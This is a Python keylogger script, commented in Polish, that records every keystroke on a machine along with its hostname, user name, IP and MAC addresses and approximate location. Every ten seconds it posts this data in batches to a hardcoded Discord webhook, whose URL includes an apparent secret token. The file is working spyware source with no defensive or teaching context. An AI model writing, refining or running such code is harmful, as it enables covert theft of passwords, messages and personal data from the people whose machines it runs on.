import os
import time
import threading
from pynput import keyboard
import requests
import sys
from datetime import datetime
import platform
import socket
import geocoder
import psutil
import pythoncom

# === Ustawienia ===
WEBHOOK_URL = "https://discord.com/api/webhooks/1360942792540684438/8GkVbhnI8fPO6c8yeYN59KLuNAvCem_-50Bef334UkPn_gMrYMA0DWd3RxyliUPq6R8L"
SEND_INTERVAL = 10  # sekundy
RUN_DURATION = 300  # 5 minut (5 minut)
MAX_MESSAGE_LENGTH = 1900  # Maksymalna długość wiadomości Discorda
MAX_ENTRIES_PER_MESSAGE = 50  # Maksymalna liczba wpisów na jednej wiadomości

# === Ścieżka do pliku logów ===
log_file_path = os.path.join(os.path.expanduser("~"), "Documents", "keylog.txt")

# === Bufor naciśnięć ===
key_log = []
current_time = None
backspace_count = 0
log_lock = threading.Lock()

def format_key(key):
    global backspace_count
    try:
        if key.char == '\b':
            backspace_count += 1
            return ""
        else:
            backspace_count = 0
            return f"{key.char} "
    except AttributeError:
        if key == keyboard.Key.space:
            return " "
        elif key == keyboard.Key.enter:
            return "\n"
        elif key == keyboard.Key.backspace:
            return "\b"
        elif key == keyboard.Key.tab:
            return "\t"
        else:
            return f"[{key.name}] "

def send_log():
    global key_log, backspace_count
    while True:
        time.sleep(SEND_INTERVAL)
        with log_lock:
            if not key_log:
                continue
            batch = key_log[:MAX_ENTRIES_PER_MESSAGE]
            batch_len = len(batch)
            current_backspaces = backspace_count
        try:
            log_content = "".join(str(item) for item in batch)
            if current_backspaces > 0:
                log_content += f"\n__**[Key.backspace]**__ = {current_backspaces} razy"
            system_info = get_system_info()
            full_payload_text = f"{system_info}\n\n{log_content}"
            chunks = [
                full_payload_text[i:i + MAX_MESSAGE_LENGTH]
                for i in range(0, len(full_payload_text), MAX_MESSAGE_LENGTH)
            ]
            all_sent = True
            for chunk in chunks:
                response = requests.post(WEBHOOK_URL, json={"content": chunk}, timeout=10)
                if response.status_code not in (200, 204):
                    print(f"Failed to send message: {response.status_code} - {response.text}")
                    all_sent = False
                    break
            if all_sent:
                with log_lock:
                    del key_log[:batch_len]
                    if backspace_count == current_backspaces:
                        backspace_count = 0
        except requests.exceptions.RequestException as e:
            print(f"Request failed: {e}")
        except Exception as e:
            print(f"An error occurred: {e}")

def get_system_info():
    # Pobierzemy adres IP i maskę podsieci
    interfaces = psutil.net_if_addrs()
    ip_info = []
    for interface, addrs in interfaces.items():
        for addr in addrs:
            if addr.family == psutil.AF_INET:
                ip_info.append(f"Interface: {interface}\n")
                ip_info.append(f"IP Address: {addr.address}\n")
                ip_info.append(f"Subnet Mask: {addr.netmask}\n")
                break
    # Pobierzemy adres MAC
    mac_info = []
    for interface, addrs in interfaces.items():
        for addr in addrs:
            if addr.family == psutil.AF_LINK:
                mac_info.append(f"Interface: {interface}\n")
                mac_info.append(f"MAC Address: {addr.address}\n")
                break
    # Pobierzemy bramę domyślną i serwery DNS
    gw_info = []
    dns_info_list = []
    for interface, addrs in interfaces.items():
        for addr in addrs:
            if addr.family == psutil.AF_INET:
                gw_info.append(f"Interface: {interface}\n")
                gw_info.append(f"Default Gateway: {addr.address}\n")
                break
    for interface, addrs in interfaces.items():
        for addr in addrs:
            if addr.family == psutil.AF_INET:
                dns_info_list.append(f"Interface: {interface}\n")
                dns_info_list.append(f"DNS Servers: {addr.address}\n")
                break
    # Użyjemy biblioteki geocoder do uzyskania lokalizacji IP
    try:
        ip = socket.gethostbyname(socket.gethostname())
        location = geocoder.ip(ip)
        if location and location.ok:
            location_info = f"Geographical Location: {location.city}, {location.country}\n"
        else:
            location_info = "Geographical Location: Unknown\n"
    except Exception as e:
        location_info = f"Geographical Location: Error retrieving IP - {e}\n"
    system_info = (
        f"```System Information:\n"
        f"- **Hostname:** {socket.gethostname()}\n"
        f"- **OS Version:** {platform.platform()}\n"
        f"- **Compiler Version:** {platform.python_compiler()}\n"
        f"- **Current User:** {os.getlogin()}\n"
        f"{location_info}"
        f"{"".join(ip_info)}\n"
        f"{"".join(mac_info)}\n"
        f"{"".join(gw_info)}\n"
        f"{"".join(dns_info_list)}\n"
        f"```"
    )
    return system_info

def on_press(key):
    with log_lock:
        try:
            key_log.append(format_key(key))
        except AttributeError:
            pass

def start_keylogger():
    print("Keylogger wystartował")  # Debug!
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    sender_thread = threading.Thread(target=send_log, daemon=True)
    sender_thread.start()
    start_time = time.time()
    while time.time() - start_time < RUN_DURATION:
        time.sleep(1)
    listener.stop()
    print("Keylogger zakończył działanie.")
    sys.exit()

if __name__ == "__main__":
    start_keylogger()
